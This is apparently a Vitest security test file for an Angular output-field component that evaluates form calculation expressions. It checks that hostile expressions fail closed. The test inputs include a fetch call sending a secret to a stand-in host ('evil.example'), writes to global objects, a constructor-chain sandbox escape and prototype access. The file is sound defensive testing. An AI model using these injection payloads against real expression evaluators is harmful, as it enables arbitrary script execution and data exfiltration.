// @vitest-environment jsdom
import { provideZonelessChangeDetection } from "@angular/core";
import { TestBed } from "@angular/core/testing";
import { FormControl } from "@angular/forms";
import {
  BrowserTestingModule,
  platformBrowserTesting,
} from "@angular/platform-browser/testing";
import { PreformsEventService, FormService } from "@preforms/angular/core";
import { OutputField } from "@preforms/ts";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { OutputFieldComponent } from "./output-field.component";

function render(calculation: string, values: Record<string, unknown> = {}) {
  TestBed.resetTestingModule();
  TestBed.configureTestingModule({
    providers: [
      provideZonelessChangeDetection(),
      PreformsEventService,
      { provide: FormService, useValue: { values: () => values, readOnly: () => false } },
    ],
  });
  const fixture = TestBed.createComponent(OutputFieldComponent);
  fixture.componentInstance.field = new OutputField({
    key: "out",
    for: ["a"],
    calculation,
  });
  fixture.componentInstance.control = new FormControl("");
  fixture.detectChanges();
  return fixture.componentInstance;
}

describe("OutputFieldComponent calculation", () => {
  beforeAll(() => {
    TestBed.initTestEnvironment(BrowserTestingModule, platformBrowserTesting());
  });

  beforeEach(() => {
    vi.spyOn(console, "error").mockImplementation(() => undefined);
  });

  afterEach(() => {
    TestBed.resetTestingModule();
    vi.restoreAllMocks();
    delete (globalThis as any).__pwned;
  });

  it("calculates from form values", () => {
    expect(render("a * b", { a: 3, b: 4 }).output).toBe(12);
  });

  // SAFE-1: a form definition from a server or user must not run arbitrary script.
  describe("hostile calculations fail closed", () => {
    it("cannot call fetch", () => {
      const fetchSpy = vi.fn();
      vi.stubGlobal("fetch", fetchSpy);

      const cmp = render("fetch('//evil.example/?c=' + a)", { a: "secret" });

      expect(fetchSpy).not.toHaveBeenCalled();
      expect(cmp.output).toBeNull();
      vi.unstubAllGlobals();
    });

    it.each(["window", "globalThis", "self", "document"])(
      "cannot reach %s",
      (name) => {
        expect(render(`${name}.__pwned = true`).output).toBeNull();
        expect((globalThis as any).__pwned).toBeUndefined();
        expect(render(`typeof ${name}`).output).not.toBe("object");
      },
    );

    it("cannot escape through constructors", () => {
      const cmp = render(
        "a.constructor.constructor('globalThis.__pwned = true')()",
        { a: {} },
      );

      expect(cmp.output).toBeNull();
      expect((globalThis as any).__pwned).toBeUndefined();
    });

    it("cannot reach the prototype chain", () => {
      expect(render("a.__proto__", { a: {} }).output).toBeNull();
      expect(render("a['__proto__']", { a: {} }).output).toBeNull();
    });
  });
});
